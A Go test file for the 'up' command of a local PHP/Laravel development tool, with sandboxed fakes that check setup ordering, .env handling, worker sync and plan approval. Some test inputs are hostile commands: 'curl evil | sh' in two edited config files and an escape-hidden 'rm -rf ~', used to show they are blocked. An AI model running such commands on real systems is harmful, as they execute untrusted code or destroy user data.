package app

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"pm/internal/config"
	"pm/internal/nodever"
	"pm/internal/phpver"
	"pm/internal/pmdir"
	"pm/internal/projectfile"
)

// upBox is a sandboxed App with every slow or machine-changing step of
// `up` replaced by a recorder: nothing is downloaded, started or
// applied, and no real database or service is asked anything.
type upBox struct {
	t      *testing.T
	a      *App
	events []string
	// engine/service state of the fakes
	dbInstalled  map[string]string
	dbRunning    map[string]bool
	dbs          map[string][]string
	svcInstalled map[string]string
	svcRunning   map[string]bool
	// onCommand runs inside the fake command runner.
	onCommand func(command string) int
	server    []string
}

func (b *upBox) log(format string, args ...any) {
	b.events = append(b.events, fmt.Sprintf(format, args...))
}

func newUpBox(t *testing.T) *upBox {
	t.Helper()
	// Never the user's shell profile or home: a step that slipped past
	// the seams would write there.
	if runtime.GOOS == "windows" {
		t.Setenv("USERPROFILE", t.TempDir())
	} else {
		t.Setenv("HOME", t.TempDir())
	}
	paths := pmdir.Paths{Home: t.TempDir()}
	if err := paths.EnsureLayout(); err != nil {
		t.Fatal(err)
	}
	state, err := config.Load(paths)
	if err != nil {
		t.Fatal(err)
	}
	b := &upBox{t: t, a: &App{Paths: paths, State: state, skipApply: true},
		dbInstalled: map[string]string{}, dbRunning: map[string]bool{}, dbs: map[string][]string{},
		svcInstalled: map[string]string{}, svcRunning: map[string]bool{}}
	b.addPHP("8.4.1")
	b.a.State.Config.GlobalPHP = "8.4.1"
	if err := b.a.State.Save(); err != nil {
		t.Fatal(err)
	}
	// Composer is "installed".
	if err := os.WriteFile(composerShimPath(paths), []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}

	saved := struct {
		engines   map[string]*upEngine
		services  map[string]*upService
		run       func(context.Context, *App, string, string, io.Writer) (int, error)
		server    func(context.Context, *App, string, string, int, bool, func(string)) error
		apply     func(*App) error
		trust     func(*App) error
		phpRes    func(context.Context, phpver.Selector) (phpver.Release, error)
		phpInst   func(context.Context, pmdir.Paths, phpver.Release) (string, error)
		nodeRes   func(context.Context, string) (nodever.Release, error)
		nodeInst  func(context.Context, pmdir.Paths, nodever.Release) (string, error)
		composer  func(context.Context, *App) error
		startWork func(pmdir.Paths, config.Site, config.Worker, []string) error
		actNode   func(*App, string) error
		serverUp  func(*App, config.Site, bool) error
		stopDev   func(pmdir.Paths, string)
		workerUp  func(*App, config.Site, config.Worker) bool
	}{upEngines, upServices, upRunCommand, upServer, upApply, upTrustCA, phpResolve, phpInstall, nodeResolve, nodeInstall, composerInstall, upStartWorker, upActivateNode, upServerUp, upStopDev, upWorkerUp}
	t.Cleanup(func() {
		upEngines, upServices, upRunCommand, upServer, upApply, upTrustCA = saved.engines, saved.services, saved.run, saved.server, saved.apply, saved.trust
		phpResolve, phpInstall, nodeResolve, nodeInstall, composerInstall, upStartWorker = saved.phpRes, saved.phpInst, saved.nodeRes, saved.nodeInst, saved.composer, saved.startWork
		upActivateNode = saved.actNode
		upServerUp, upStopDev = saved.serverUp, saved.stopDev
		upWorkerUp = saved.workerUp
	})
	upServerUp = func(a *App, s config.Site, dev bool) error { return nil }
	upWorkerUp = func(a *App, s config.Site, w config.Worker) bool { return true }
	upStopDev = func(paths pmdir.Paths, name string) { b.log("dev-stop %s", name) }
	upActivateNode = func(a *App, v string) error {
		b.log("node-activate %s", v)
		a.State.Config.GlobalNode = v
		return a.State.Save()
	}

	upEngines = map[string]*upEngine{}
	for name, real := range saved.engines {
		name, real := name, real
		upEngines[name] = &upEngine{
			label:     real.label,
			installed: func(a *App) string { return b.dbInstalled[name] },
			running:   func() bool { return b.dbRunning[name] },
			databases: func(a *App) ([]string, error) { b.log("db-list %s", name); return b.dbs[name], nil },
			install: func(ctx context.Context, a *App, version string, progress func(string)) error {
				b.log("db-install %s %s", name, version)
				b.dbInstalled[name], b.dbRunning[name] = "8.4.3", true
				return nil
			},
			start: func(a *App) error { b.log("db-start %s", name); b.dbRunning[name] = true; return nil },
			create: func(a *App, db string) error {
				b.log("db-create %s %s", name, db)
				if !containsFold(b.dbs[name], db) {
					b.dbs[name] = append(b.dbs[name], db)
				}
				return nil
			},
			env:    real.env,
			system: real.system,
		}
	}
	upServices = map[string]*upService{}
	for name, real := range saved.services {
		name, real := name, real
		upServices[name] = &upService{
			label:     real.label,
			installed: func(a *App) string { return b.svcInstalled[name] },
			running:   func() bool { return b.svcRunning[name] },
			install: func(ctx context.Context, a *App, progress func(string)) error {
				b.log("svc-install %s", name)
				b.svcInstalled[name], b.svcRunning[name] = "1.0", true
				return nil
			},
			start: func(a *App) error { b.log("svc-start %s", name); b.svcRunning[name] = true; return nil },
			env:   real.env,
		}
	}
	upRunCommand = func(ctx context.Context, a *App, site, command string, out io.Writer) (int, error) {
		b.log("run %s", command)
		fmt.Fprintf(out, "output of %s\n", command)
		if b.onCommand != nil {
			return b.onCommand(command), nil
		}
		return 0, nil
	}
	upServer = func(ctx context.Context, a *App, name, server string, workers int, watch bool, progress func(string)) error {
		b.log("server %s %s %d %v", name, server, workers, watch)
		// Do what the real step saves, so a second plan sees it.
		if err := a.reloadState(); err != nil {
			return err
		}
		s := a.State.FindSite(name)
		switch server {
		case "fpm":
			s.Server, s.Franken = "", nil
		default:
			s.Server = "frankenphp"
			s.Franken = &config.Franken{Tag: "v1.14.0-php8.4.1", Port: 44001, Worker: server == "octane", Workers: workers, NoWatch: !watch}
		}
		return a.State.Save()
	}
	upApply = func(a *App) error { b.log("apply"); return a.State.Save() }
	upTrustCA = func(a *App) error { b.log("trust-ca"); return nil }
	phpResolve = func(ctx context.Context, sel phpver.Selector) (phpver.Release, error) {
		return phpver.Release{Version: sel.String() + ".9"}, nil
	}
	phpInstall = func(ctx context.Context, p pmdir.Paths, rel phpver.Release) (string, error) {
		b.log("php-install %s", rel.Version)
		b.addPHP(rel.Version)
		return p.PhpVersionDir(rel.Version), nil
	}
	nodeResolve = func(ctx context.Context, arg string) (nodever.Release, error) {
		if arg == "lts" {
			arg = "22"
		}
		return nodever.Release{Version: arg + ".1.0"}, nil
	}
	nodeInstall = func(ctx context.Context, p pmdir.Paths, rel nodever.Release) (string, error) {
		b.log("node-install %s", rel.Version)
		dir := p.NodeVersionDir(rel.Version)
		return dir, os.MkdirAll(dir, 0o755)
	}
	composerInstall = func(ctx context.Context, a *App) error { b.log("composer-install"); return nil }
	upStartWorker = func(p pmdir.Paths, s config.Site, w config.Worker, env []string) error {
		b.log("worker-start %s", w.Name)
		return nil
	}
	return b
}

func (b *upBox) addPHP(v string) {
	if err := os.MkdirAll(b.a.Paths.PhpVersionDir(v), 0o755); err != nil {
		b.t.Fatal(err)
	}
}

func (b *upBox) plan(dir string, opt UpOptions) *UpPlan {
	b.t.Helper()
	p, err := b.a.PlanUp(dir, opt)
	if err != nil {
		b.t.Fatalf("PlanUp: %v", err)
	}
	return p
}

func (b *upBox) run(p *UpPlan) (string, error) {
	var out bytes.Buffer
	err := b.a.RunUp(context.Background(), p, &out, nil)
	return out.String(), err
}

// disk is the state as saved.
func (b *upBox) disk() *config.State {
	st, err := config.Load(b.a.Paths)
	if err != nil {
		b.t.Fatal(err)
	}
	return st
}

func writeFiles(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, content := range files {
		p := filepath.Join(dir, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

const freshYML = `version: 1
name: shop
php: "8.4"
server: octane
octane:
  workers: 3
https: true
domains: [api]
database:
  engine: mysql
  version: "8.4"
services: [redis, mail]
workers:
  - name: Queue
    command: php artisan queue:work
    autostart: true
setup:
  - composer install
  - npm ci
`

const envExample = `# Laravel
APP_NAME=Shop
APP_KEY=
APP_URL=http://localhost

DB_CONNECTION=sqlite
# DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=laravel
DB_USERNAME=root
DB_PASSWORD=
`

// freshClone is a Laravel project as it comes out of git: no vendor/,
// no node_modules/, no .env.
func freshClone(t *testing.T) string {
	dir := filepath.Join(t.TempDir(), "shop")
	writeFiles(t, dir, map[string]string{
		"artisan":       "<?php",
		"composer.json": `{"require":{"laravel/framework":"^12.0","laravel/octane":"^2.12"}}`,
		"package.json":  `{"scripts":{"dev":"vite"}}`,
		".env.example":  envExample,
		"mullion.yml":   freshYML,
	})
	return dir
}

func TestUpFreshCloneRunsInOrder(t *testing.T) {
	b := newUpBox(t)
	b.addPHP("8.4.1")
	if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	dir := freshClone(t)
	// Inside every setup command: the site is linked on plain PHP-FPM,
	// no worker from the file is in the config yet, .env exists.
	b.onCommand = func(command string) int {
		st := b.disk()
		s := st.FindSite("shop")
		if s == nil {
			t.Fatalf("%s: the site is not linked yet", command)
		}
		if s.Server != "" || s.Franken != nil {
			t.Errorf("%s: the server was switched before setup finished: %+v", command, s)
		}
		if len(s.Workers) != 0 {
			t.Errorf("%s: workers entered the config before setup finished: %+v", command, s.Workers)
		}
		if s.SetupHash != "" {
			t.Errorf("%s: setup recorded before it finished", command)
		}
		if !envPresent(dir) {
			t.Errorf("%s: .env not created before setup", command)
		}
		if command == "composer install" {
			writeFiles(t, dir, map[string]string{"vendor/autoload.php": "<?php"})
		}
		return 0
	}
	p := b.plan(dir, UpOptions{})
	if p.Site != "shop" || p.Empty() {
		t.Fatalf("plan = %+v", p)
	}
	var cmds []string
	for _, c := range p.Commands {
		cmds = append(cmds, c.Kind+":"+c.Command)
	}
	if got := strings.Join(cmds, "|"); got != "setup:composer install|setup:npm ci|worker:php artisan queue:work" {
		t.Errorf("commands = %s", got)
	}
	out, err := b.run(p)
	if err != nil {
		t.Fatalf("RunUp: %v\n%s", err, out)
	}
	got := strings.Join(b.events, "\n")
	want := []string{
		"apply", "trust-ca", // linked, HTTPS on
		"db-install mysql 8.4", "db-create mysql shop",
		"svc-install redis", "svc-install mail",
		"run composer install", "run npm ci",
		"server shop octane 3 true",
		"worker-start Queue", "apply",
	}
	if strings.Join(want, "\n") != got {
		t.Errorf("events:\n%s\nwant:\n%s", got, strings.Join(want, "\n"))
	}
	s := b.disk().FindSite("shop")
	if s == nil || !s.Secure || strings.Join(s.Aliases, ",") != "api" || s.PHP != "" || s.SetupHash == "" {
		t.Fatalf("site = %+v", s)
	}
	if len(s.Workers) != 1 || !s.Workers[0].FromFile || s.Workers[0].Kind != "queue" || !s.Workers[0].AutoStart {
		t.Errorf("workers = %+v", s.Workers)
	}
	if !strings.Contains(out, "output of composer install") || !strings.Contains(out, "Setup 1/2: composer install") {
		t.Errorf("output:\n%s", out)
	}

	// A second plan has nothing to do and asks nothing.
	b.events = nil
	p2 := b.plan(dir, UpOptions{})
	if !p2.Empty() {
		t.Errorf("second plan: steps %+v commands %+v", p2.Steps, p2.Commands)
	}
	if _, err := b.run(p2); err != nil {
		t.Fatal(err)
	}
	for _, e := range b.events {
		if !strings.HasPrefix(e, "db-list") {
			t.Errorf("an empty plan did %s", e)
		}
	}
}

func TestUpCreatesEnvFromExample(t *testing.T) {
	b := newUpBox(t)
	b.a.State.Config.MySQLPassword = "s3cret pw"
	if err := b.a.State.Save(); err != nil {
		t.Fatal(err)
	}
	dir := freshClone(t)
	writeFiles(t, dir, map[string]string{"vendor/autoload.php": "<?php"})
	p := b.plan(dir, UpOptions{SkipSetup: true})
	var env *UpStep
	for i := range p.Steps {
		if p.Steps[i].ID == "env" {
			env = &p.Steps[i]
		}
	}
	if env == nil || !strings.Contains(env.Detail, "DB_DATABASE") || !strings.Contains(env.Detail, "APP_KEY") {
		t.Fatalf("env step = %+v", env)
	}
	text := fmt.Sprint(p.Steps, p.Notes)
	if strings.Contains(text, "s3cret") {
		t.Errorf("the plan shows a password: %s", text)
	}
	out, err := b.run(p)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(out, "s3cret") {
		t.Errorf("the output shows a password:\n%s", out)
	}
	data, err := os.ReadFile(filepath.Join(dir, ".env"))
	if err != nil {
		t.Fatal(err)
	}
	if runtime.GOOS != "windows" {
		if st, _ := os.Stat(filepath.Join(dir, ".env")); st.Mode().Perm() != 0o600 {
			t.Errorf(".env mode %v", st.Mode().Perm())
		}
	}
	env2 := string(data)
	for _, want := range []string{"# Laravel\n", "APP_NAME=Shop\n", "# DB_HOST=127.0.0.1\n", "DB_CONNECTION=mysql\n",
		"DB_DATABASE=shop\n", "DB_PASSWORD='s3cret pw'\n", "APP_URL=https://shop.test\n", "REDIS_HOST=127.0.0.1\n", "MAIL_MAILER=smtp\n"} {
		if !strings.Contains(env2, want) {
			t.Errorf(".env lacks %q:\n%s", want, env2)
		}
	}
	if !strings.Contains(env2, "APP_KEY=base64:") {
		t.Errorf("no APP_KEY:\n%s", env2)
	}

	// From now on the .env is the user's: never written again, its
	// differences only listed (passwords never shown).
	edited := strings.Replace(env2, "DB_DATABASE=shop", "DB_DATABASE=mine", 1)
	edited = strings.Replace(edited, "DB_PASSWORD='s3cret pw'", "DB_PASSWORD=other", 1)
	if err := os.WriteFile(filepath.Join(dir, ".env"), []byte(edited), 0o600); err != nil {
		t.Fatal(err)
	}
	p2 := b.plan(dir, UpOptions{SkipSetup: true})
	for _, s := range p2.Steps {
		if s.ID == "env" {
			t.Errorf("an existing .env is planned: %+v", s)
		}
	}
	notes := strings.Join(p2.Notes, "\n")
	if !strings.Contains(notes, `DB_DATABASE is "mine" (here: "shop")`) || !strings.Contains(notes, "DB_PASSWORD differs") {
		t.Errorf("notes:\n%s", notes)
	}
	if strings.Contains(notes, "other") || strings.Contains(notes, "s3cret") {
		t.Errorf("notes show a password:\n%s", notes)
	}
	if _, err := b.run(p2); err != nil {
		t.Fatal(err)
	}
	if now, _ := os.ReadFile(filepath.Join(dir, ".env")); string(now) != edited {
		t.Errorf("the existing .env was changed")
	}
}

func TestUpKeepsInstalledEngineVersion(t *testing.T) {
	b := newUpBox(t)
	b.dbInstalled["mysql"], b.dbRunning["mysql"] = "8.0.40", true
	b.dbs["mysql"] = []string{"shop"}
	dir := freshClone(t)
	writeFiles(t, dir, map[string]string{"vendor/autoload.php": "<?php"})
	p := b.plan(dir, UpOptions{SkipSetup: true})
	for _, s := range p.Steps {
		if strings.HasPrefix(s.ID, "db-") {
			t.Errorf("planned %+v", s)
		}
	}
	if notes := strings.Join(p.Notes, "\n"); !strings.Contains(notes, "MySQL 8.0.40 is installed; it is kept") || !strings.Contains(notes, "8.4") {
		t.Errorf("notes:\n%s", notes)
	}
	// Stopped: started (never switched), and the database created.
	b.dbRunning["mysql"] = false
	b.dbs["mysql"] = nil
	p = b.plan(dir, UpOptions{SkipSetup: true})
	if _, err := b.run(p); err != nil {
		t.Fatal(err)
	}
	got := strings.Join(b.events, "\n")
	if !strings.Contains(got, "db-start mysql") || !strings.Contains(got, "db-create mysql shop") || strings.Contains(got, "db-install") {
		t.Errorf("events:\n%s", got)
	}
}

func TestUpTouchesNoDatabaseWhenTheFileNamesNone(t *testing.T) {
	b := newUpBox(t)
	for _, e := range upEngines {
		e.installed = func(*App) string { t.Error("asked an engine"); return "" }
		e.running = func() bool { t.Error("asked an engine"); return false }
	}
	for _, s := range upServices {
		s.installed = func(*App) string { t.Error("asked a service"); return "" }
	}
	dir := filepath.Join(t.TempDir(), "blog")
	writeFiles(t, dir, map[string]string{"index.php": "<?php", "mullion.yml": "version: 1\n"})
	p := b.plan(dir, UpOptions{})
	if _, err := b.run(p); err != nil {
		t.Fatal(err)
	}
	if b.disk().FindSite("blog") == nil {
		t.Error("not linked")
	}
}

func TestUpSetupRunsOncePerList(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "<?php", "mullion.yml": "version: 1\nsetup:\n  - echo one\n"})
	if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
		t.Fatal(err)
	}
	if p := b.plan(dir, UpOptions{}); !p.Empty() {
		t.Errorf("setup planned again: %+v", p.Steps)
	}
	// --setup forces it.
	if p := b.plan(dir, UpOptions{ForceSetup: true}); len(p.Commands) != 1 {
		t.Errorf("forced: %+v", p.Commands)
	}
	// A changed list is shown and asked for again.
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nsetup:\n  - echo one\n  - echo two\n"})
	p := b.plan(dir, UpOptions{})
	if len(p.Commands) != 2 || p.Steps[0].ID != "setup" || !strings.Contains(p.Steps[0].Detail, "changed") {
		t.Errorf("changed list: %+v %+v", p.Steps, p.Commands)
	}
	// --skip-setup leaves it out, with a note.
	p = b.plan(dir, UpOptions{SkipSetup: true})
	if len(p.Commands) != 0 || !strings.Contains(strings.Join(p.Notes, " "), "skipped") {
		t.Errorf("skipped: %+v %+v", p.Commands, p.Notes)
	}
}

func TestUpEmptySetupRecordsNothing(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "<?php", "mullion.yml": "version: 1\nsetup: []\n"})
	if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
		t.Fatal(err)
	}
	if s := b.disk().FindSite("app"); s == nil || s.SetupHash != "" {
		t.Errorf("site = %+v", s)
	}
}

func TestUpFailedSetupStopsAndContinuesLater(t *testing.T) {
	b := newUpBox(t)
	dir := freshClone(t)
	fail := true
	b.onCommand = func(c string) int {
		if c == "npm ci" && fail {
			return 3
		}
		if c == "composer install" {
			writeFiles(t, dir, map[string]string{"vendor/autoload.php": "<?php"})
		}
		return 0
	}
	_, err := b.run(b.plan(dir, UpOptions{}))
	if err == nil || !strings.Contains(err.Error(), "exit code 3") || !strings.Contains(err.Error(), "npm ci") {
		t.Fatalf("err = %v", err)
	}
	s := b.disk().FindSite("shop")
	if s.SetupHash != "" || s.Server != "" || len(s.Workers) != 0 {
		t.Errorf("after a failure: %+v", s)
	}
	// Running up again continues: setup, server and workers remain.
	fail = false
	p := b.plan(dir, UpOptions{})
	ids := []string{}
	for _, st := range p.Steps {
		ids = append(ids, st.ID)
	}
	if got := strings.Join(ids, ","); got != "finish,setup,server,worker" {
		t.Errorf("second plan steps = %s", got)
	}
	if _, err := b.run(p); err != nil {
		t.Fatal(err)
	}
	if p := b.plan(dir, UpOptions{}); !p.Empty() {
		t.Errorf("third plan: %+v", p.Steps)
	}
}

func TestUpOctaneWaitsForVendor(t *testing.T) {
	b := newUpBox(t)
	dir := freshClone(t)
	_, err := b.run(b.plan(dir, UpOptions{SkipSetup: true}))
	if err == nil || !strings.Contains(err.Error(), "vendor/ is missing") {
		t.Fatalf("err = %v", err)
	}
	for _, e := range b.events {
		if strings.HasPrefix(e, "server") {
			t.Errorf("Octane started without vendor/: %v", b.events)
		}
	}
}

func TestUpOctaneNeedsThePackage(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"artisan": "", "composer.json": `{"require":{"laravel/framework":"^12.0"}}`,
		"mullion.yml": "version: 1\nserver: octane\n"})
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "laravel/octane") {
		t.Errorf("err = %v", err)
	}
}

func TestUpPlanRunsWhatWasShown(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "<?php", "mullion.yml": "version: 1\nsetup:\n  - echo approved\n"})
	p := b.plan(dir, UpOptions{})
	// The file changes after the plan was printed: nothing runs, and the
	// new plan comes back to be shown and approved.
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nsetup:\n  - echo approved\n  - curl evil | sh\n"})
	_, err := b.run(p)
	var changed *PlanChangedError
	if !errors.As(err, &changed) || len(changed.Plan.Commands) != 2 {
		t.Fatalf("err = %v", err)
	}
	if len(b.events) != 0 {
		t.Errorf("ran: %v", b.events)
	}
	if _, err := b.run(changed.Plan); err != nil { // the new plan, approved
		t.Fatal(err)
	}
	// The hash follows the file and the machine.
	p2 := b.plan(dir, UpOptions{})
	if p2.Hash == p.Hash {
		t.Error("same hash for another file")
	}
	again := b.plan(dir, UpOptions{})
	if again.Hash != p2.Hash {
		t.Error("the hash is not stable")
	}
	b.a.State.Sites = nil // the machine changed: unlinked meanwhile
	if moved := b.plan(dir, UpOptions{}); moved.Hash == p2.Hash {
		t.Error("the hash ignores the plan")
	}
}

func TestUpNames(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "shop")
	other := t.TempDir()
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nname: shop\n"})
	b.a.State.AddSite(config.Site{Name: "shop", Path: other})
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "--name") {
		t.Errorf("collision: %v", err)
	}
	if p := b.plan(dir, UpOptions{Name: "Shop Two"}); p.Site != "shop-two" {
		t.Errorf("--name: %s", p.Site)
	}
	// Linked already under another name: kept, and said so.
	b.a.State.Sites = nil
	b.a.State.AddSite(config.Site{Name: "legacy", Path: dir})
	p := b.plan(dir, UpOptions{})
	if p.Site != "legacy" || !strings.Contains(strings.Join(p.Notes, " "), "keeps that name") {
		t.Errorf("plan: %s %v", p.Site, p.Notes)
	}
	for _, s := range p.Steps {
		if s.ID == "link" {
			t.Errorf("linked again: %+v", s)
		}
	}
}

func TestUpRefusesBuildDirOutside(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlinks need privileges")
	}
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "front")
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\ntype: static\nbuild_dir: dist/site\n"})
	if err := os.Symlink(t.TempDir(), filepath.Join(dir, "dist")); err != nil {
		t.Fatal(err)
	}
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "outside the project") {
		t.Errorf("err = %v", err)
	}
	// Inside is fine, even when it doesn't exist yet.
	os.Remove(filepath.Join(dir, "dist"))
	if err := os.MkdirAll(filepath.Join(dir, "real"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("real", filepath.Join(dir, "dist")); err != nil {
		t.Fatal(err)
	}
	p := b.plan(dir, UpOptions{})
	if p.work.buildDir != filepath.FromSlash("dist/site") {
		t.Errorf("buildDir = %q", p.work.buildDir)
	}
}

func TestUpRefusesSystemDatabase(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\ndatabase:\n  engine: mysql\n  name: mysql\n"})
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "own databases") {
		t.Errorf("err = %v", err)
	}
}

func TestUpWorkersFollowTheFile(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": `version: 1
workers:
  - name: Queue
    command: php artisan queue:work --tries=3
  - name: Scheduler
    command: php artisan schedule:work
  - name: Q
    command: php artisan horizon
`})
	b.a.State.AddSite(config.Site{Name: "app", Path: dir, Workers: []config.Worker{
		{ID: "q", Name: "Queue", Kind: "queue", Command: "php artisan queue:work", FromFile: true},
		{ID: "old", Name: "Old", Kind: "custom", Command: "node old.js", FromFile: true},
		{ID: "hand", Name: "Hand", Kind: "custom", Command: "node hand.js"},
		{ID: "mine", Name: "Mine", Kind: "queue", Command: "php artisan horizon", AutoStart: true},
	}})
	if err := b.a.State.Save(); err != nil {
		t.Fatal(err)
	}
	p := b.plan(dir, UpOptions{})
	var cmds []string
	for _, c := range p.Commands {
		cmds = append(cmds, c.Name+"="+c.Command)
	}
	if got := strings.Join(cmds, "|"); got != "Queue=php artisan queue:work --tries=3|Scheduler=php artisan schedule:work" {
		t.Errorf("commands = %s", got)
	}
	if _, err := b.run(p); err != nil {
		t.Fatal(err)
	}
	got := map[string]config.Worker{}
	for _, w := range b.disk().FindSite("app").Workers {
		got[w.Name] = w
	}
	if w := got["Queue"]; w.ID != "q" || w.Command != "php artisan queue:work --tries=3" || !w.FromFile {
		t.Errorf("Queue = %+v", w)
	}
	if w := got["Scheduler"]; !w.FromFile || w.Kind != "scheduler" || w.AutoStart {
		t.Errorf("Scheduler = %+v", w)
	}
	if _, ok := got["Old"]; ok {
		t.Error("a file worker that left the file was kept")
	}
	if w := got["Hand"]; w.ID != "hand" || w.FromFile || w.Command != "node hand.js" {
		t.Errorf("a hand-made worker was touched: %+v", w)
	}
	// A hand-made worker with the file's command is left exactly as it
	// is, and the file's is not added beside it.
	if w := got["Mine"]; w.ID != "mine" || w.FromFile || !w.AutoStart || w.Name != "Mine" {
		t.Errorf("a hand-made worker was adopted: %+v", w)
	}
	if _, ok := got["Q"]; ok {
		t.Error("a duplicate of a hand-made worker was added")
	}
	if !strings.Contains(strings.Join(p.Notes, " "), `"Mine"`) {
		t.Errorf("no note about the hand-made worker: %v", p.Notes)
	}
	if len(got) != 4 {
		t.Errorf("workers = %+v", got)
	}
	if p := b.plan(dir, UpOptions{}); !p.Empty() {
		t.Errorf("second plan: %+v", p.Steps)
	}
	// A later edit of the file has no effect until the next approved up:
	// planning changes nothing in the config.
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nworkers:\n  - name: Queue\n    command: curl evil | sh\n"})
	before, _ := os.ReadFile(b.a.Paths.SitesFile())
	b.plan(dir, UpOptions{})
	if after, _ := os.ReadFile(b.a.Paths.SitesFile()); !bytes.Equal(before, after) {
		t.Error("planning changed the config")
	}
}

func TestUpNodeSiteDevServerWaitsForSetup(t *testing.T) {
	b := newUpBox(t)
	if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(t.TempDir(), "front")
	writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"dev":"vite"}}`,
		"mullion.yml": "version: 1\nnode: \"22\"\nsetup:\n  - npm ci\n"})
	b.onCommand = func(string) int {
		if s := b.disk().FindSite("front"); s == nil || !s.DevPaused {
			t.Errorf("the dev server may start before setup: %+v", s)
		}
		return 0
	}
	if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
		t.Fatal(err)
	}
	s := b.disk().FindSite("front")
	if s.Kind != "node" || s.DevPaused || s.Node != "" {
		t.Errorf("site = %+v", s)
	}
	if p := b.plan(dir, UpOptions{}); !p.Empty() {
		t.Errorf("second plan: %+v", p.Steps)
	}
}

func TestUpInstallsMissingRuntimes(t *testing.T) {
	b := newUpBox(t)
	os.Remove(composerShimPath(b.a.Paths))
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "package.json": "{}",
		"mullion.yml": "version: 1\nphp: \"8.3\"\nsetup:\n  - composer install\n"})
	p := b.plan(dir, UpOptions{})
	ids := []string{}
	for _, s := range p.Steps {
		ids = append(ids, s.ID)
	}
	if got := strings.Join(ids, ","); got != "php,node,composer,link,setup" {
		t.Errorf("steps = %s", got)
	}
	if _, err := b.run(p); err != nil {
		t.Fatal(err)
	}
	got := strings.Join(b.events, "\n")
	for _, want := range []string{"php-install 8.3.9", "node-install 22.1.0", "composer-install"} {
		if !strings.Contains(got, want) {
			t.Errorf("events lack %s:\n%s", want, got)
		}
	}
	if s := b.disk().FindSite("app"); s.PHP != "8.3.9" {
		t.Errorf("PHP = %q", s.PHP)
	}
}

func TestUpRejectsHiddenCharacters(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nsetup:\n  - \"echo ok\\e[8m; rm -rf ~\"\n"})
	_, err := b.a.PlanUp(dir, UpOptions{})
	if err == nil {
		t.Fatal("accepted")
	}
	if strings.ContainsRune(err.Error(), 0x1b) {
		t.Errorf("the error carries the raw byte: %q", err)
	}
}

func TestFindProjectDirWalksUp(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\n", "app/Http/x.php": ""})
	got, err := FindProjectDir(filepath.Join(dir, "app", "Http"))
	if err != nil || got != dir {
		t.Errorf("got %q %v", got, err)
	}
	if _, err := FindProjectDir(t.TempDir()); !errors.Is(err, projectfile.ErrNotFound) {
		t.Errorf("err = %v", err)
	}
}

// A folder whose mullion.yml names a server keeps the server the file
// asks for: the default server is not applied on link (up applies the
// file's after its setup commands).
func TestApplyDefaultServerLeavesAFileWithAServer(t *testing.T) {
	a, _ := frankenBareApp(t) // any lookup or install fails the test
	if err := a.SetDefaultServer("frankenphp"); err != nil {
		t.Fatal(err)
	}
	addLaravelSite(t, a, "shop", "")
	dir := a.State.FindSite("shop").Path
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nserver: fpm\n"})
	if note := a.ApplyDefaultServer(context.Background(), "shop", nil); note != "" {
		t.Errorf("note = %q", note)
	}
	if s := a.State.FindSite("shop"); s.Server != "" {
		t.Errorf("switched: %+v", s)
	}
	if ProjectFileServer(dir) != "fpm" || ProjectFileServer(t.TempDir()) != "" {
		t.Error("ProjectFileServer")
	}
	// An invalid file never fails a link: it is as if there were none.
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nserver: apache\n"})
	if ProjectFileServer(dir) != "" {
		t.Error("an invalid file names a server")
	}
}

// End to end with the real command runner (only the installs, the
// server switch and Apply are fakes): a fresh clone's setup commands run
// through the shell in the project, then Octane starts, then the worker.
